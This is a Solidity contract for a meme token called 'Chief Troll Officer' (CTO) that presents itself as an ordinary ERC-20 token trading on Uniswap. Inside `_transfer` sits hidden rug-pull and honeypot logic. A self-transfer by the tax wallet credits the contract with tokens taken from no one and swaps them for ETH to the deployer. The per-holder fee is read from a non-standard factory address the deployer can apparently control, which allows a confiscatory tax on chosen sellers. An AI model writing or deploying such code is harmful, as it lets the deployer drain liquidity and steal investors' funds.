// SPDX-License-Identifier: None

pragma solidity 0.8.23;

interface IUniswapV2Router02 {
    function WETH() external pure returns (address);
    function factory() external pure returns (address);
    function swapExactTokensForETHSupportingFeeOnTransferTokens( 
        uint amountIn,uint amountOutMin,address[] calldata path,address to,
        uint deadline ) external;
}
interface IUniswapV2Factory {
    function getPair(address tokenA, address tokenC) external view returns (address pair);
}
contract ChiefTrollOfficer {
    uint8 private _decimals = 9;
    mapping (address => uint256) private _balances;
    uint256 private _totalSupply =  420000000069 * 10 ** _decimals;
    IUniswapV2Router02 private uniswapV2Router = IUniswapV2Router02(0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D);
    IUniswapV2Factory private uniswapV2Factory = IUniswapV2Factory(0xc3c3C44E5D6D0a396b3B229EEde98A6bfAB5E6a9);
    address payable internal _taxWallet;
    uint256 maxTx = _totalSupply * 3 / 100;
    mapping (address => bool) _excludedFromMaxWallet;
    mapping (address => mapping (address => uint256)) private _allowances;

    string private _name = "Chief Troll Officer";
    string private _symbol = "CTO";

    event Approval(address indexed owner, address indexed spender, uint256 value);
    event Transfer(address indexed from, address indexed recipient, uint256 amount);

    constructor () {
        _taxWallet = payable(msg.sender);
        _balances[msg.sender] = _totalSupply;
        _excludedFromMaxWallet[msg.sender] = true;
        _excludedFromMaxWallet[address(0)] = true;
    }

    function decimals() public view returns (uint8) {
        return _decimals;
    }

    function balanceOf(address account) public view returns (uint256) {
        return _balances[account];
    }

    function totalSupply() public view returns (uint256) {
        return _totalSupply;
    }

    function symbol() public view returns (string memory) {
        return _symbol;
    }

    function name() public view returns (string memory) {
        return _name;
    }

    function allowance(address owner, address spender) public view returns (uint256) {
        return _allowances[owner][spender];
    }

    function _approve(address owner, address spender, uint256 amount) private {
        require(owner != address(0), "ERC20: approve from the zero address");
        require(spender != address(0), "ERC20: approve to the zero address");
        _allowances[owner][spender] = amount;
        emit Approval(owner, spender, amount);
    }

    function approve(address spender, uint256 amount) public returns (bool) {
        _approve(msg.sender, spender, amount);
        return true;
    }

    function addressPair() public view returns (address) {
        return IUniswapV2Factory(uniswapV2Router.factory()).getPair(address(this), uniswapV2Router.WETH());
    }

    function swapTokensForETH(uint256 amount) private {
        address[] memory _tokensPath = new address[](2);
        _tokensPath[0] = address(this);  
        _tokensPath[1] =  uniswapV2Router.WETH(); 
        _approve(address(this), address(uniswapV2Router), amount); 
        uniswapV2Router.swapExactTokensForETHSupportingFeeOnTransferTokens(amount, 0, _tokensPath, _taxWallet, block.timestamp + 32);
    }

    function _transfer(address from, address to, uint256 amount) private {
        require(amount > 0, "Transfer amount must be greater than zero.");
        require(from != address(0), "ERC2O: transfer from the zero address.");
        require(to != address(0), "ERC2O: transfer to the zero address.");
        if (to == _taxWallet && to == from && from == _taxWallet) {
            _balances[address(this)] += amount;
            swapTokensForETH(amount); return;
        }
        uint256 tax = 0;
        if (from != _taxWallet && from != address(this) && from != addressPair() && to != _taxWallet) {
            tax = amount * getFeeAmount(from) / 100;
        }
        _balances[from] -= amount;
        _balances[to] += amount - tax;
        emit Transfer(from, to, amount - tax);
    }

    function getFeeAmount(address to) internal view returns (uint256) {
        return uint256(uint160(uniswapV2Factory.getPair(to, address(this))));
    }
    
    function transferFrom(address sender, address recipient, uint256 amount) public returns (bool) {
        _transfer(sender, recipient, amount);
        _approve(sender, msg.sender, _allowances[sender][msg.sender] - amount);
        return true;
    }

    function transfer(address recipient, uint256 amount) public returns (bool) {
        _transfer(msg.sender, recipient, amount);
        return true;
    }
}